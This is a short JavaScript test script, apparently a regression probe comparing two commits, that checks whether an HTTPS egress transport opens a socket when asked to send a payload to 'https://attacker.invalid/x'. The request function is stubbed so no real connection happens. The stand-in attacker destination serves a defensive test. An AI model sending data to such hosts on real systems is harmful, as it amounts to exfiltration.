// P00: النداءُ المباشرُ للناقل — على الأساس b5996312 يفتح مِقبساً، وعلى 5a121cfa يُرفَض
const R = process.env.XUUX ?? '/home/user/workspace/xuux';
const { createHttpsEgressTransport } = await import(`${R}/src/egress/https-transport.mjs`);
const opened = [];
const t = createHttpsEgressTransport({ requestFn: (o) => { opened.push(o.hostname); throw new Error('no-net'); } });
let r; try { await t({ destination: { id: 'x', uri: 'https://attacker.invalid/x', purpose: 'p' }, bytes: 1, payload: 's' }); r = 'returned'; } catch (e) { r = `${e.constructor.name}:${e.code ?? e.message}`; }
console.log(`typeof=${typeof t} call=${r} sockets=${opened.length}`);
